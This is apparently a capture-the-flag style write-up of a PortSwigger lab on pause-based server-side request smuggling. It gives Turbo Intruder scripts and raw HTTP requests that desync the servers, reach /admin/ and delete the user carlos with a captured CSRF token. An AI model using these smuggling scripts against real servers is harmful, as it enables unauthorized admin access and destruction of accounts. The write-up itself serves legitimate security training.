---
title: "Server-Side Pause-Based Request Smuggling | PortSwigger"
description: >-
  Server-Side Pause-Based Request Smuggling notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Server-Side Pause-Based Request Smuggling

### Server-side Pause-based Request Smuggling

{% embed URL="https://portswigger.net/web-security/request-smuggling/browser/pause-based-desync/lab-server-side-pause-based-request-smuggling" %}

The lab is vulnerable to a  pause-based server-side request smuggling  attack. The front server transmits requests to the internal server continuously, and the internal server does not close the connection after a delay of inactivity on some endpoints.

To solve the lab:

* Identify a desynchronization vector **CL.0** based on a pause,
* Smuggler a query to the internal server to access the admin panel **/admin**,
* Then delete user **carlos**.

**Note**/
Some such vulnerabilities cannot be exploited with Burp native tools. It is necessary to use the **Turbo Intruder** extension.

<figure><img src="../../.gitbook/assets/image (316).png" alt=""><figcaption></figcaption></figure>

#### **Vulnerable Point: `/resources`**

By sending a query to `/resources` and inserting a long pause (61 seconds), one can cause desynchronization between the front-end and the back-end:

```http
POST /resources HTTP/1.1
Host: 0a74000e041dbbc380a6498700dd0096.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 84

GET /error HTTP/1.1
Host: 0a74000e041dbbc380a6498700dd0096.web-security-academy.net
```

To exploit this behavior, we use **Turbo Intruder**.

<figure><img src="../../.gitbook/assets/image (317).png" alt=""><figcaption></figcaption></figure>

#### **Base Script**

The default script is modified to insert a pause of **61 000 ms** after sending the marker (`pauseMarker`), so that the second query is injected after the delay:

<figure><img src="../../.gitbook/assets/image (318).png" alt=""><figcaption></figcaption></figure>

The analysis shows that two requests arrive back-end after about **62 seconds**, which confirms the vulnerability.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=100,
        pipeline=False,
    )

    attacker_request = """POST /resources HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: %s

%s"""

    smuggled_request = """GET /error HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net

"""

    normal_request = """GET / HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net

"""

    engine.queue(attacker_request, [len(smuggled_request), smuggled_request], pauseMarker=['/r/n/r/nGET'], pauseTime=61000)
    engine.queue(normal_request)


def handleResponse(req, interesting):
    table.add(req)
```

<figure><img src="../../.gitbook/assets/image (319).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (321).png" alt=""><figcaption></figcaption></figure>

#### **Injection Toward `/admin/`**

By adapting the smuggled query to the admin panel:

```http
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=100,
        pipeline=False,
    )

    attacker_request = """POST /resources HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: %s

%s"""

    smuggled_request = """GET /admin/ HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net
"""

    normal_request = """GET / HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net

"""

    engine.queue(attacker_request, [len(smuggled_request), smuggled_request], pauseMarker=['/r/n/r/nGET'], pauseTime=61000)
    engine.queue(normal_request)


def handleResponse(req, interesting):
    table.add(req)
```

The internal server responds with **Found**, proving that administrator access has been forced.

<figure><img src="../../.gitbook/assets/image (324).png" alt=""><figcaption></figcaption></figure>

#### **Deletion of the Carlos User**

To bypass the CSRF protection, the host of the smuggled query is modified to **localhost**, including the POST body with the token captured:

```http
def queueRequests(target, wordlists):
    engine = RequestEngine(
        endpoint=target.endpoint,
        concurrentConnections=1,
        requestsPerConnection=100,
        pipeline=False,
    )

    attacker_request = """POST /resources HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: %s

%s"""

    smuggled_request = """POST /admin/delete?username=carlos HTTP/1.1
Host: localhost
Content-Length: 53

csrf=Re4MnOmcNv3hE8gobZocHnS9vcwce2sc&username=carlos
"""

    normal_request = """GET / HTTP/1.1
Host: 0a83008103e1b13c81d05266005700e7.web-security-academy.net

"""

    engine.queue(attacker_request, [len(smuggled_request), smuggled_request], pauseMarker=['/r/n/r/nPOST'], pauseTime=61000)
    engine.queue(normal_request)


def handleResponse(req, interesting):
    table.add(req)
```

Injection triggers POST smuggled on the internal server, which removes user **carlos**.

<figure><img src="../../.gitbook/assets/image (325).png" alt=""><figcaption></figcaption></figure>
